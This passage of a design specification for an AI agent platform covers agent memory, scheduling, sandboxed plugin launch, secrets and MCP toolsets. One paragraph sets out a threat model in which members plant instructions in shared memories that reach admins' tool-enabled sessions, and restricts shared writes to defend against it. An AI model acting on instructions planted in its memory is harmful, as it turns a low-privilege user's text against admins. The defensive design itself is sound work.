Memories are rows in a per-agent SQLite database, `agents/<agent>/memory.db` (section 11.3). Only
core memories are loaded into the prompt; the agent finds the rest with `memory_recall`. So the cap
(`memory_cap`) bounds what is always in the prompt, not everything the agent can remember about a
scope.

- Data model: a memory has an integer `id`, which the model names it by, and `content` of at most
  1,000 characters. It records its owner (a user by internal id, a group by channel instance and
  conversation, or nobody for a memory written by a config job), `shared`, `core`, its creation and
  update times, and the session it was written in. One memory holds one fact. The database has its
  own schema migrations and an FTS5 table over `content` kept current by triggers, as `search` is
  for messages (section 11.4).
- Visibility: a private memory (`shared = false`) is visible only in its owner's sessions: that
  user's direct and job sessions, or that group conversation. A user's memories never appear in a
  group, and a group's never in a participant's DM. A shared memory is visible in every session of
  the agent. A memory a session can't see is reported as unknown, with the same message as an id
  that doesn't exist, so ids of other scopes' memories leak nothing.
- Core: the model sets `core` when it adds a memory and can change it later. The prompt's `# Memory`
  section lists the core memories visible in the session, each as `#12 (core): ...` with its id,
  under a heading per scope: shared, then the user's (DM or job session) or the group's (group
  session), then in a DM `USER.md`. A scope's usage header, such as `[67% — 1,474/2,200]`, is shown
  only for scopes the model may write; a shared section with nothing in it is left out when the
  model can't write it.
- Snapshot: memory is copied into `system` at session start and refreshed after compaction. Writes
  during a session show in the tool result, not in the prompt, so other running sessions see a new
  fact only after they compact or start anew. This also keeps the prompt cache stable.
- Caps: `memory_cap` (default 2,200 characters) caps the total characters of core memories in each
  scope: shared, each user, and each group, per agent. Memories that aren't core are not capped. The
  cap is checked inside the write transaction, so concurrent sessions can't break it. An add or edit
  that would exceed it fails, and the error gives the overflow and lists that scope's core memories
  with their sizes, so the model can shorten, forget, or demote some in its next call. A change that
  doesn't grow a scope is always allowed, so a scope left over a lowered cap can still shrink.
  Marking a core memory shared or private moves it between scopes and is checked in the target
  scope.
- Tools: four core tools, with closed JSON schemas. `memory_add(content, core?, shared?)` returns
  the new id; `core` and `shared` default to false. `memory_edit(id, content?, core?, shared?)`
  changes at least one of them and replaces the whole content: whole-entry replace was risky when
  one entry held many facts, and a memory holds one. `memory_forget(id)` deletes the row; no history
  is kept. `memory_recall(query, limit?)` searches the memories visible in the session, core ones
  included. Every result shows the affected memory with its id and flags, and for a core change the
  usage of each scope it touched. Content is trimmed, can't be empty, and is at most 1,000
  characters; the error messages say what to do.
- Recall: the query is plain words, each quoted and OR-ed, with no query syntax. Hits are ranked by
  bm25, the most recently updated first on ties; `limit` defaults to 10 and is at most 50. Each hit
  shows its id, flags, content, and creation and update times. The tool is read-only and
  parallel-safe.
- Search: `memory_search` is FTS5 over transcripts only, kept current by triggers on `messages`.
  It's scoped to the current context: in a DM, that user's DM sessions with this agent; in a group,
  that group's transcript. Embedding search is not in v1.

Shared memories reach every prompt of a global agent, including the tool-enabled DMs of admins, so a
member or a group must not be able to plant instructions in one. Creating a shared memory, marking
one shared, and editing or forgetting one are therefore accepted only in turns whose requester is an
admin, and in config job turns, since an admin set those jobs up; anyone else gets an error and
their private memories are unaffected. The exception is a user agent (section 3.1): only its owner
takes turns with it, so the owner may write its shared memories in every session type. Un-sharing a
memory makes it private to the person who un-shared it. In a group, any participant can use the
group's private memories. Who speaks varies per turn, so the group's prompt treats shared memories
as not writable, and shows no usage for them, unless the agent is a user agent. In a DM or job
session, a requester other than the session's user can't use its private memories.

A config job has no requester, so there is nobody whose private memories it could use: its tools see
and write shared memories only, and what it writes has no owner. Its prompt is built per session,
not per turn, and can't tell it from the user's own job session, so the prompt still lists that
user's core memories, which the job's tools can neither read nor change.

`USER.md` is written only by people, by hand or in the web UI, never by an agent, and is loaded only
in that user's DMs. What an agent learns about a user goes into that agent's private memories for
that user. The old `MEMORY.md` files and the `memory` tool they were written through are gone;
existing files stay on disk, ignored, and nothing is migrated.

### 6.8 Context overflow

When a session's prompt approaches the model's context limit, the core summarizes older history into
a summary record. The prompt then uses the summary plus recent messages. Original messages stay in
SQLite. Starting a new session after an idle period is an opt-in setting per agent. The summary is
written by the agent's `compaction_model` (section 6.10).

### 6.9 Output

The model writes Markdown, and channels receive it as CommonMark. Each channel renders it into its
own format (section 10). Providers always stream. Each channel declares an output mode in
`ChannelInfo`:

- `deltas`: the channel streams live output. In v1 only the built-in web channel does; plugin
  channels showing live output by editing a sent message is deferred.
- `blocks`: the core sends whole chunks, flushed at paragraph boundaries outside code fences and at
  the end of the message.

Reasoning blocks never reach channels. Tool calls and their results reach only a `deltas` channel
whose live-output hook shows them: the web chat shows each call's input and output as it runs.

### 6.10 Models and fallback

An agent lists models in order as `<provider instance>/<model id>` (split at the first `/`):

```toml
models = ["anthropic/claude-sonnet-4-5", "openrouter/anthropic/claude-sonnet-4.5"]
compaction_model = "ollama/qwen3:8b"   # optional; defaults to models
# Jobs can pick their own model (section 6.11).
```

A provider instance is stored in the database and an admin changes it while Doozers runs (section
11.2), so a model can name a provider that doesn't exist or isn't running. The agent still loads:
its page flags the model, and a turn on it fails with the reason ("there is no provider `x`: add it
on the Model providers page", or "the provider `x` is disabled: …").

A user can own provider instances too (section 11.2). Their agents write them `my:<name>/<model>`,
split at the first `/` with the leading `my:` marking a user's instance, so `my:ollama/qwen3:8b`
keeps the `:` of its model id. Only the owner's agents may use one: a global agent that names `my:`
is refused when it is created or edited, and a user agent whose `my:` provider is missing or
disabled, or whose owner is disabled, is flagged and fails its turns with the reason. A user's
provider is a different instance from a global one of the same name, and it can reach only public
HTTPS addresses. Members manage theirs on their own Model providers page.

Who may use a global provider in their own agents is its access, set on the admin's page: every user
(the default) or listed users. Access limits a user's agents only. Global agents use any global
provider, whoever talks to them, and a user's own providers have no access. A user who isn't listed
is flagged and fails turns the way a missing provider does, with a reason that says an admin limited
it. Removing a user deletes their provider instances and secrets and takes them off every access
list.

Fallback rules are reopened (_Deferred, D63_). Current design:

- Each request uses the first model. On a retryable error (rate limit, overloaded, 5xx, timeout) it
  retries that request on the next model. The next request starts from the first again.
- Falling back to a different API family drops `Opaque` reasoning data from the history sent.
- Fallbacks are logged and recorded in usage (section 11.7).

### 6.11 Scheduling

There is one scheduler and one kind of job. A periodic check-in (what other agents call a heartbeat)
is just a job.

```toml
[[jobs]]
id = "check-in"               # stable id, used by `job_runs`
cron = "*/30 * * * *"
session = "isolated"          # isolated (default) | dm
idle_only = true              # wait while a turn runs in the user's DM
active_hours = "08:00-22:00"  # in the job's timezone
model = "ollama/qwen3:8b"     # optional; defaults to the agent's models
prompt_file = "check-in.md"   # relative to agents/<agent>/; or prompt = "..."
deliver_to = "stephen"
ask_to = "deliver_to"         # optional; without it, `ask` tools are denied (section 6.4)
```

- Config jobs live in `agent.toml`. Runtime jobs come from the core tool `schedule`, which lets the
  agent create, list, and cancel jobs for the requesting user ("remind me at 5"). Runtime jobs live
  in SQLite, record their creator and the conversation they were scheduled in, run with the
  creator's rights (section 6.4), and deliver to that user. `schedule list` also shows config jobs,
  read-only.
- A job's DM is the conversation a runtime job was scheduled in. Config jobs, runtime jobs made on
  the web jobs page, and runtime jobs whose channel instance is gone use the user's DM on their
  default identity instead.
- `session = "isolated"` starts each run with a fresh context: the delivery user's core memories
  and, optionally (`dm_excerpt = N`), the last N messages of the job's DM. `session = "dm"` runs in
  the DM's session as its own queued turn, never merged into user messages.
- Output: a reply of exactly `NO_REPLY` sends nothing and stores nothing. Anything else is delivered
  into the conversation a runtime job was scheduled in, or else to the user's default identity, and
  appended to the job's DM session as an assistant message, so a reply to it has context.
- Each job's last run time is kept in the `job_runs` table, keyed by the job's `id`. Missed runs
  while the core was down are coalesced into one run at startup.
- Time zone: the job's user's, else the default time zone in `doozers.toml` (section 11.2), else the
  system time zone. Agents have no time zone of their own.

Every proactive send (job output, approval prompts, login codes) goes through the `outbox` table
(section 11.4). It's retried with backoff until the channel accepts it, so output from a job that
fires before WhatsApp or IMAP have reconnected isn't lost. Each row expires: approval prompts and
login codes when the approval or code does, everything else after 24 hours. An expired row is
dropped and logged with its instance, recipient, and kind. A proactive send is addressed to an
identity (section 8.5), or, for a runtime job scheduled in a conversation, to that conversation on
its channel instance (`SendRequest.conversation_id`, which works on channels that can't initiate).

## 7. Plugins

### 7.1 Kinds and naming

| Kind       | What it is                                                     | Protocol                 |
| ---------- | -------------------------------------------------------------- | ------------------------ |
| `provider` | `doozers-provider-<name>` binary                               | gRPC `ProviderService`   |
| `channel`  | `doozers-channel-<name>` binary                                | gRPC `ChannelService`    |
| `environment` | `doozers-environment-<name>` binary                            | gRPC `EnvironmentService` |
| `toolset`  | Any MCP server: a stdio command or an HTTP URL                  | MCP (section 7.10)       |

A first-party toolset is a stdio MCP server configured with `command` like any other: toolsets have
no component and no plugin binary name.

Each `[<kind>.<name>]` table in `doozers.toml` defines the plugin `<name>`. Its `component` defaults
to the table name and is a built-in or the binary `doozers-<kind>-<component>`, and a table can
reuse a built-in under another name (`[provider.ollama] component = "openai"`). The table also holds
the plugin's `address` and `insecure` when it is remote, its `sandbox` grants, and its limits. The
built-ins are available under their own names with no table: the providers `anthropic` and `openai`
(OpenAI-compatible), the channel `web`, and the toolset `mcp` (a remote MCP server). The admin
Plugins page lists every plugin with its kind, its component or address, and its connection state.
Until channels are stored in the database too, a channel's table still carries the settings of its
one instance (`config`). A provider's or toolset's table only defines the plugin: its instances are
rows of the database (section 11.2), and a provider's `config` and a stdio toolset's `env` are
imported once.

For gRPC plugins, the core checks that the kind in `Describe` matches the `<type>` in the binary
name, and refuses the plugin otherwise.

### 7.2 Instances

One process per configured instance. Two IRC networks are two `doozers-channel-irc` processes, each
with its own config and sandbox grants. RPCs carry no instance id. Instance config is described in
section 11.2.

An instance name is how you refer to an instance of a plugin: in its config, commands, routes, tool
prefixes, and the web UI. It isn't a permanent id, and renaming changes it. Every instance has a row
in the `instances` table, with an id that is never reused, and the database refers to the instance
by that id: sessions, the inbox, usage, routes, and the rest keep their rows when the name changes,
and so do the group memories in the agents' memory databases. A removed instance keeps its row as a
tombstone, so its history keeps its key and its name is free again. Providers, channels,
environments, and toolsets have separate namespaces: one of each can be named `aperture`, and the
kinds keep their rows, directories, pid files, and sandbox specs apart. A name is unique within its
kind, ignoring case, so a case-insensitive file system never gives two instances of a kind one
directory.

A provider, a channel, and a toolset are renamed in the web UI, while Doozers runs. The manager
renames the row and, for a provider, rewrites the models of the agents that name it, and for a
toolset the tool globs, with an undo. A channel's files are keyed by its id (`data/channel/<id>/`,
its pid file, its sandbox spec), and a toolset's (its data directory and its cache), so a rename
moves nothing and a channel rename rewrites no agent: the plugin stops and starts again under the
new name, and the router's list of routes is read again. A provider has no directory, since its row
and its secrets belong to its id. `doozers toolset rename <old> <new>` does the same through the
running core. The web channel is the one instance of the built-in plugin `web`, and it can't be
added, removed, or renamed.

A user can own channel instances too, of any channel plugin but `web`. A user's channel is a
different instance from a global one of the same name, and it accepts only its owner's identities
and routes only by its own routes (sections 3.2 and 6.1). Its secrets are in the user's space of the
secret store. A disabled user's channels don't connect, and removing the user deletes them.

An environment is renamed with `doozers environment rename <old> <new>`, with the core stopped: it
renames the instance in the database, renames the directories (`data/environment/<name>/`), and
renames the instance's config (the `[environment.<old>]` table in `doozers.toml`, section 11.2). The
command only touches the environment's instance, directories, and table. Doozers doesn't check for a
rename done in the config alone: the renamed instance starts with no data, and the old name's rows
and directories stay where they are, unused. The command finishes such a hand-rename only before the
renamed instance has started: launching it creates `data/environment/<new>/`, and then `<new>` has
data and the command refuses. Renaming an environment that has no `component` key keeps its
component by writing `component = "<old>"`, since the component defaults to the instance name.
Renaming an environment also rewrites the name in each agent's `environments` list.

### 7.3 Discovery and enablement

The core looks for `doozers-<type>-<name>` in `<root>/plugins/`, then on `$PATH`. Only configured
instances run; installing a binary does nothing by itself. A future registry installs into
`<root>/plugins/`.

### 7.4 Launch

This section covers gRPC plugins (providers and channels). Stdio MCP servers launch through the same
trampoline and sandbox, but their transport is the stdin/stdout pipe pair, which is just as private
as a socket pair; MCP's `initialize` exchange is the handshake, and there's no fd 3, token, or
handshake line (section 7.10).

The plugin never creates or listens on a socket. The core hands it one end of a connected socket
pair, so no other process can reach it.

1. The core creates a Unix `socketpair` and spawns the plugin through the sandbox trampoline
   (section 12) with:
   - the argument `socket`: the plugin's only one. A plugin binary has two subcommands: `socket`
     (this section) and `serve` (section 7.6). A plugin that gets no subcommand, or one that isn't
     `socket`, while `DOOZERS_PLUGIN_MAGIC` is set, can tell that it's launched by a core that
     doesn't know about the subcommands, and exits with a message. A plugin that predates
     subcommands ignores the argument.
   - fd 3: the plugin's end of the pair.
   - stdin: a pipe the core keeps open. The core writes one line, a random per-launch token, and
     nothing more.
   - A scrubbed environment:
     - `DOOZERS_PLUGIN_MAGIC`: a fixed cookie. Run by hand without it, a plugin prints that it's a
       Doozers plugin and exits. A usability check, not security.
     - `DOOZERS_PLUGIN_PROTOCOLS`: the major plugin protocol versions the core speaks, e.g. `1`.
     - `DOOZERS_PLUGIN_DATA`: the instance's data directory (section 11.6).
     - `TMPDIR`: a private temp directory inside the data directory.
2. The plugin reads the token, serves gRPC on fd 3, and prints one line to stdout with go-plugin's
   field layout: `1|<protocol>|fd|3|grpc`. That's the handshake version, the protocol major it
   chose, the transport, the address, and the wire protocol.
3. The core checks the line, calls `Describe` over its end of the pair, checks the kind, calls
   `Configure`, and registers the `Remote*` adapter.
4. Every RPC carries the token as `authorization: Bearer <token>` metadata, and the SDK rejects
   calls without it. With a private socket pair this is a second layer, not the main one.
5. All RPCs share the one HTTP/2 connection. If it breaks, the core restarts the plugin; there is no
   reconnect.

`tonic` serves on the one pre-connected stream (`serve_with_incoming_shutdown` with a one-item
stream that then stays pending) and the core connects over it with a one-shot connector; the
transport spike confirmed this, with 16 MiB limits and the bearer token. See
[Plugin transport](technical/plugin-transport.md) for the exact setup and its caveats.

Because plugins never need to create Unix sockets, seccomp denies `socket(AF_UNIX, ...)` to every
plugin without an explicit grant (section 12). On every supported kernel that closes the paths a
sandboxed plugin could otherwise use: the admin socket, other plugins, D-Bus, systemd-resolved,
`docker.sock`, and SSH or GPG agent sockets. Landlock can only restrict connecting to Unix sockets
from kernel 7.1 (ABI 9).

After the handshake line, stdout is drained and ignored. Stderr is captured line by line into the
core log under the instance's span. `doozers-plugin-sdk` does the plugin side of all this.

Failures:

- No line within 10 seconds, a malformed line, or an exit before the line: the launch fails, the
  plugin's stderr is logged, and the restart backoff (section 7.5) applies.
- No shared protocol version: the plugin writes an error to stderr and exits. The core logs it and
  doesn't retry until the binary changes (its path, size, or modification time).

Orphaned plugins: if the core dies without stopping its plugins (SIGKILL, crash), two mechanisms
clean up:

- stdin: the core holds each plugin's stdin pipe open after writing the token. When it reaches
  end-of-file, the core is gone and the plugin exits. This is the only case in which a plugin exits
  on its own. `doozers-plugin-sdk` does it automatically; plugins in other languages must implement
  it.
- pid files: the core records each launched plugin in `run/pids/<kind>/<instance>.pid`, outside
  every plugin's writable directories. At startup, before launching an instance, it kills any
  process still recorded there whose executable is the expected plugin binary.

### 7.5 Lifecycle

| Event       | Behavior                                                                                |
| ----------- | --------------------------------------------------------------------------------------- |
| Start       | Every configured instance at boot, which also refreshes its cached tool list (7.9).    |
| Health      | `grpc.health.v1` check every 30 s.                                                      |
| Crash       | Restart with exponential backoff from 1 s, capped at 5 min; reset after 10 min healthy. |
| Idle        | Toolsets may stop after `idle_stop` minutes (off by default) and relaunch on next call. |
| Added       | A channel added in the web UI starts, and one changed or removed stops or restarts, without restarting `doozers` (the others: _Deferred, D28_). |
| Restart     | An admin restarts one channel instance, or every instance of a plugin, in the web UI.    |
| Stop        | `Shutdown` with a deadline, then SIGTERM, then SIGKILL.                                 |

### 7.6 Remote plugins

User-run plugins reached over TCP, with optional TLS and a bearer token or OAuth client credentials.
The credentials are not in `doozers.toml`. They are set on the plugin's page in the web UI: the
method, the bearer token, or the OAuth client id, token URL, scopes, and client secret. The settings
are a `plugins` row (section 11.4) and the secret values are in the secret store, at
`plugins/<kind>/<name>/bearer-token` and `plugins/<kind>/<name>/oauth-client-secret`. Values are
write-only: a page says whether one is set and never shows it, and a blank field keeps it.

- A remote plugin with no credentials yet isn't connected, and its status says "needs connection
  credentials". A change to its credentials reconnects it at once.
- On the first start, each remote table's `auth` is imported once: its secret values are resolved
  from `secrets.toml` or the environment and put in the store, and, when upgrading an existing
  install, a table without `auth` imports as "no authentication". After that `auth` is ignored, with
  a warning at every start.
- Plain TCP to a non-loopback address is refused unless the instance sets `insecure = true`. TLS
  also authenticates the plugin to the core; without it, anyone on the path could inject messages or
  tool results.
- Unreachable at startup or later: Doozers runs degraded and retries with backoff. While a toolset
  is down, new sessions don't get its tools; existing sessions keep them, and calls to them fail
  (section 6.4). A down channel simply has no traffic.
- The core only calls `Shutdown` (optionally) and disconnects; it never manages the process.
- OAuth authorization code grant: not in v1.
- Remote plugins manage their own state.
- Every shipped channel plugin is runnable this way:
  `doozers-channel-<name> serve [--config <file>]` binds TCP, with TLS if given a certificate, and
  checks a static bearer token. The SDK parses its transport settings (`listen`, `data`, `tls_cert`,
  `tls_key`, `token_file`; each also a flag), which are the same for every plugin. The token is
  `DOOZERS_<KIND>_<NAME>_TOKEN` or `token_file` (refused if group or others can read it), and
  `serve` won't start without one unless `--no-auth` says to accept anyone. OAuth verification isn't
  part of it: a plugin that wants it calls `serve_remote` itself.
- The plugin's own settings (a Discord bot token, an IRC server) belong to each channel instance
  (section 7.7), so they cross the network to the plugin in that instance's `Configure`. Reading
  plugin settings on the plugin's own machine, so that a secret never leaves it, is deferred.
- A remote channel plugin serves many instances. The core opens one connection per instance, and
  each connection has its own `Configure`, event stream, and blobs. The SDK builds one channel from
  each connection's `Configure`, and closing the connection drops it. A plugin without an instance
  (a `Describe` to build a form) is a connection that configures nothing, so it makes no state and
  doesn't disturb the running ones. One instance's backlog can't hold up another's, and one can't
  fetch another's blobs.
- A remote instance's state outlives its connections. `ConfigureRequest.instance_key` is a random
  key of the instance's own, the same on every connection and never another instance's. The core
  generates 128 bits when it creates the instance's row (`instances.instance_key`), and a rename
  keeps it. It isn't the instance's name, which people change, or a database id, which two cores
  sharing a plugin server would both have. The SDK opens the instance's spool, blobs, and data
  directory in `<data>/instances/<hex(sha256(key))>/` when `Configure` arrives, so the next
  connection finds the files the channel left and sends the events the core hadn't acked again. The
  core stores events by id, so a repeat is dropped. A connection that sends no key gets a directory
  that is deleted with it.
- One connection holds a key at a time, and the newest wins. A `Configure` for a key another
  connection holds closes the older one, which the core would see as stale or half open, and waits
  for its channel to be dropped and its tasks to stop before it opens the directory. So an instance
  has one channel, one login to its network, and one pump on its spool.
- The state is deleted when the core removes the instance (`ShutdownRequest.forget`, which the core
  sends if it can reach the plugin) and when nothing has used it for 30 days, which covers an
  instance removed while the plugin was unreachable.
- Isolation between instances of a remote plugin is the plugin's. One remote plugin server holds
  every connected instance's settings, secrets included, in memory. Only the plugin's code and its
  operator keep users apart, so plugins whose users don't trust each other are launched, one process
  and data directory per instance.
- Environment plugins are the exception to the bullets about remote channels. A remote environment
  plugin reads its own settings from the `[config]` table of its `--config` file, and the core
  refuses `config` together with `address` for an environment instance (the SDK also refuses a
  non-empty `config` in `Configure`). Its settings are mostly credentials for something on the
  plugin's own host, such as a container engine or registry logins, so they stay there instead of
  crossing the network.

### 7.7 Configuration and secrets

- The core sends the instance's `config` table (section 11.2) to the plugin, as JSON, in
  `Configure`. The plugin validates it and returns an error naming the bad key; the core logs it and
  doesn't start the instance. Built-ins validate their own config types the same way. Before that,
  the core checks the config against the fields the plugin declares in `Describe` (section 8.2).
- Credentials live in the secret store and are set in the web UI. `secrets.toml` and the
  `{ secret = "name" }` and `{ env = "NAME" }` references of `doozers.toml` are retired. They are
  resolved for the one-time import of the tables that have them (providers, channels, stdio toolset
  fields, remote plugins' `auth`, the web channel's proxy secret), and at every start for the
  `config` of environments, which have no place in the store yet (#238). Everywhere else, and after
  an import, they are ignored with a warning naming the key. A channel's table is imported once its
  plugin has answered `Describe`, so its references stay in use until then, and no warning advises
  removing them or `secrets.toml` while any channel awaits. A reference that can't be resolved fails
  the import that needs it before it records anything (a channel that awaits keeps running on its
  table), and one in an environment's `config` fails loading, so no secret is lost. `secrets.toml`
  is read only when a reference needs it, is not checked for its mode, and is never deleted. Plugins
  receive plain values.
- The local secret store (`doozers_core::secrets`): values sealed with AES-256-GCM in `doozers.db`,
  under a data key wrapped by the key in `<root>/secret.key`, behind a `SecretProvider` trait that
  Vault and `doozers-secret-*` plugins will also implement (#29).
- A remote plugin's connection credentials (section 7.6) are secrets at `plugins/<kind>/<name>/…`,
  set in the web UI. The shared secret of the web channel's trusted-proxy TCP listener is the secret
  at `web/proxy-secret`, set on the Trusted proxy page.
- A secret setting of an instance stored in the database (an API key, a header value) is a secret at
  `instances/<id>/<field>`, set in the web UI. Its value is write-only: a form says only that one is
  stored, a blank field keeps it, and removing the instance deletes it.
- Validation errors, logs, and `doozers status` never show a value at a secret path; they show the
  path and `<redacted>`.

### 7.8 Versioning

- Proto packages carry a major version: `doozers.plugin.v1`, `doozers.provider.v1`, and so on.
- The core offers the major versions it speaks in `DOOZERS_PLUGIN_PROTOCOLS`; the plugin picks the
  highest one it shares and reports it in the handshake line (section 7.4).
- Within a major version, changes are additive only, enforced with `buf breaking` in CI.
- Optional features are typed capability fields in `Describe` (section 8.2).
- The core advertises itself too: `DescribeRequest` carries the core's protocol minor version and a
  list of feature names, so a newer plugin knows whether this core understands a newer field.
- Unknown variants: the core acks and ignores a `ChannelEvent` it doesn't recognize (so the plugin
  doesn't resend it forever), and ignores unknown `CompleteResponse` and `CallServerMessage`
  variants. Plugins ignore unknown fields and fall back to defaults.

### 7.9 Tool discovery cache

Every instance starts at boot, so problems show up then, not at the first tool call. The cache
exists so a toolset can stop when idle and still have its tools offered to the model.

- Cached in `<root>/cache/`: `Describe` output for gRPC plugins, and each toolset's tool list.
- Key: the program, the version the server reports (`Describe.version` or MCP `serverInfo.version`),
  and a hash of the instance config taken before secrets are resolved. A gRPC plugin's binary is
  identified by its path, size, and modification time, never by a hash of its contents (hashing a
  large binary takes seconds, at every launch); a stdio toolset's program by its SHA-256, and a
  remote server by its address. The version catches upgrades of interpreted servers whose launcher
  script doesn't change.
- Refreshed on every start of the instance (at boot, and whenever an idle toolset relaunches) and
  whenever an MCP server sends `notifications/tools/list_changed`. A refreshed list reaches new
  sessions only (section 6.4).
- While a toolset is stopped for idleness, the model sees its cached tools; the first call
  relaunches it. A remote server's list is refreshed at boot and on `list_changed`.

### 7.10 Toolsets: MCP

Toolsets are MCP servers, and the core contains the MCP client (`rmcp`). There is no
Doozers-specific toolset protocol: any MCP server works as a toolset unchanged, and a first-party
toolset is a stdio MCP server written with `rmcp` and configured with `command` like any other.

Each toolset instance is one MCP server: a row of the `instances` table (section 7.2) of a toolset
plugin. Admins make, edit, rename, and remove them in the web UI (Admin → MCP servers) and the admin
RPCs while Doozers runs, and members do the same for their own on You → MCP servers. There are two
toolset plugins:

- A stdio plugin: a `[toolset.<name>]` table of `doozers.toml`, written by the operator: a required
  `command` (an absolute path or a name on the operator's `PATH`) with `args` and `env`, the sandbox
  grants and limits, and `fields`, the settings an instance fills in (each becomes an environment
  variable of the server). The table creates no instance. Each instance of the plugin launches its
  own process through the sandbox trampoline (section 12), one sandbox per instance, with the
  table's `env` and the instance's values of the fields.
- `mcp`, built in: a remote server, a streamable HTTP `url` with no authentication, a bearer token,
  basic authentication, or OAuth, where each user signs in with their own account. The deprecated
  HTTP+SSE transport is not supported, and `rmcp` no longer ships a client for it. Remote servers
  run elsewhere and aren't sandboxed by the core.

A web login must not be able to choose a program for Doozers to run on the host, its arguments, its
environment, or its sandbox grants: installing and running code on the host is an operator act, and
connecting to a remote server is not. So an instance sets only the fields its plugin declares, and
the program is the table's. A `[toolset.<name>]` table with `url` in `doozers.toml` is ignored, with
a warning at every start.

The first start imports each stdio table as the global instance `<name>` of the plugin `<name>`, so
the tool names don't change, and gives it the secret `env` entries that a field of the same name
declares. The remote servers that earlier versions stored in the database become instances of `mcp`
with the same names and ids, and their credentials and users' OAuth tokens move to the instance's
id. A stored server whose name an instance already has stays where it was and is listed on the MCP
servers page until its name is free.

The instance name is the tool prefix: a toolset named `github` gives `github__create_issue`.
Everything an instance keeps (its data directory, its tool-list cache, its secrets, and each user's
OAuth tokens) is keyed by its id, so a rename changes the prefix, rewrites the agents' `tools` and
`ask` globs, and moves nothing.

A member can have toolset instances of their own: an instance of `mcp` with any authentication
method, or of a stdio plugin with its own values for the plugin's fields. They add them on You → MCP
servers, and the owner's agent forms have a box for each. A user's instance is used by the user's
own agents only, and its tools are named `my_<name>__<tool>` (section 6.5). The name only has to be
unique among the user's own toolset instances. A connection the core makes for one follows the user
address limits (a public address over HTTPS, plus `[core] user_networks`), a member can't offer
skill directories on the host, and a disabled user's instances don't connect. Removing a user
deletes their instances and secrets, which sit in the user's own space of the secret store
(`users/<user>/instances/<id>/…`). A user's OAuth server is signed in by the owner alone, on
Connections, where it is listed as `my_<name>`.

How MCP maps onto Doozers:

| MCP                                     | Doozers                                                      |
| --------------------------------------- | ------------------------------------------------------------ |
| `tools/list`                            | The instance's tools, prefixed and cached (section 7.9)      |
| `notifications/tools/list_changed`      | Refresh the tool list                                        |
| `tools/call` result content             | `ToolResult` blocks; images and audio go to the blob store   |
| `notifications/progress`                | Progress (logged; shown on `deltas` channels)                |
| `notifications/cancelled`               | Sent on deadline, `/stop`, or turn cancellation              |
| `elicitation/create`                    | A mid-call approval or question, asked through the channel (section 6.4) |
| `annotations.readOnlyHint`              | Ignored: untrusted. Parallelism is operator config, `parallel = true` per instance |

Media into tools: when tool input contains `{"$media": "<id>"}`, the core copies the blob into the
stdio server's `TMPDIR` and replaces the value with that file's path. Remote servers don't receive
media in v1.

Skills: a toolset instance may list skill directories with `skills = [...]`. First-party toolset
packages install theirs next to the binary, at `share/doozers/<name>/skills/` under the install
prefix. Their skills are named `<instance>__<skill>`.

Making stdio servers work under the sandbox:

- At config time the core resolves `command` with the operator's `PATH` and adds its install prefix
  (e.g. `/opt/homebrew`, a venv) to the instance's read and execute grants.
- Servers should be installed ahead of time. Running `npx -y` or `uvx` at call time needs network
  and writable package caches, which the default sandbox doesn't grant.
- A stdio server that needs the network gets a port grant, e.g.
  `sandbox = { network = ["tcp:443"] }`.
- A stdio MCP server exits when its stdin closes, which also covers orphan cleanup if the core dies.
- The container image (section 14.2) has no Node or Python; use HTTP servers there or extend the
  image.

## 8. gRPC contracts

### 8.1 Conventions

- The core is always the gRPC client, over the socket pair from section 7.4. Plugins never call the
  core; plugin-to-core messages travel only on streams the core opened. A go-plugin-style broker can
  be added later if a feature needs plugin-initiated calls.
- These contracts cover provider and channel plugins. Toolsets speak MCP instead (section 7.10).
- Every gRPC plugin serves `doozers.plugin.v1.PluginService`, `grpc.health.v1.Health`, and exactly
  one kind service.
- Shared message types live in `doozers.types.v1` and mirror section 5.
- Message size: the SDK and the `Remote*` adapters set explicit limits (default 16 MiB per message)
  instead of `tonic`'s 4 MiB default, which a long `CompleteRequest` would exceed. Media never
  counts against it; it moves as blobs (section 8.3).

### 8.2 Base service

```proto
syntax = "proto3";
package doozers.plugin.v1;

service PluginService {
  rpc Describe(DescribeRequest) returns (DescribeResponse);
  rpc Configure(ConfigureRequest) returns (ConfigureResponse);
  rpc Shutdown(ShutdownRequest) returns (ShutdownResponse); // drain hint
  rpc PutBlob(stream PutBlobRequest) returns (PutBlobResponse);   // core to plugin
  rpc GetBlob(GetBlobRequest) returns (stream GetBlobResponse);   // plugin to core
  rpc ReleaseBlob(ReleaseBlobRequest) returns (ReleaseBlobResponse);
}

enum PluginKind {
  PLUGIN_KIND_UNSPECIFIED = 0;
  PLUGIN_KIND_PROVIDER = 1;
  PLUGIN_KIND_CHANNEL = 2;
  reserved 3;              // toolsets are MCP servers (section 7.10)
}

message DescribeRequest {
  uint32 core_protocol_minor = 1;     // section 7.8
  repeated string core_features = 2;  // e.g. "channel.status", "blob.release"
}
message DescribeResponse {
  reserved 4, 12;                // 4: config schema, deferred (plugins validate in Configure);
                                 // 12: toolset capabilities
  PluginKind kind = 1;
  string name = 2;               // <name> from doozers-<type>-<name>
  string version = 3;            // the plugin's own version
  SandboxGrants requested_grants = 5; // section 12.4; advisory, shown in `doozers status`, never applied
  repeated InstanceField instance_fields = 6; // the settings an instance has (see below)
  bool declares_instance_fields = 7;          // announces that instance_fields is filled in
  oneof capabilities {
    doozers.provider.v1.ProviderCapabilities provider = 10;
    doozers.channel.v1.ChannelCapabilities channel = 11;
  }
}

message InstanceField {
  string key = 1;                 // a name in the instance's config, or a dotted path ("imap.host")
  string label = 2;               // for a form
  string help = 3;
  InstanceFieldType type = 4;     // STRING, INTEGER, BOOLEAN, ENUM, STRING_LIST
  bool required = 5;              // a required field has no default
  string default_json = 6;        // empty for none; a secret has none
  bool secret = 7;                // a string only
  repeated string choices = 8;    // for ENUM
}

message ConfigureRequest {
  string instance = 1;    // instance name, for logs and messages
  string config_json = 2; // secrets already resolved
  bytes instance_key = 3; // remote channels: the instance's own random key, the same on every
                          // connection of it (section 7.6); empty from a core that sends none
}
message ConfigureResponse {
  string identity_namespace = 1; // channels only, e.g. "whatsapp", "irc:libera.chat" (section 3.2)
}
message ShutdownRequest {
  bool forget = 1;        // remote channels: the instance was removed, so delete its state (7.6)
}
```

`instance_fields` lists the settings an instance of the plugin has. Instances are created in the web
UI (the plan for runtime instances is issue #219), so a form is built from the list.

- A field has a key, a label, help text, a type (string, integer, boolean, enum with `choices`, list
  of strings, byte size, duration, or string map), whether it's required, a default, whether it's a
  secret, and whether it's multiline. A secret is a string or a string map with no default. A
  required field has no default. A byte size is a whole number of bytes or text such as `"50 MiB"`,
  and a duration is text such as `"1h30m"`, as in `doozers.toml` (section 11.2).
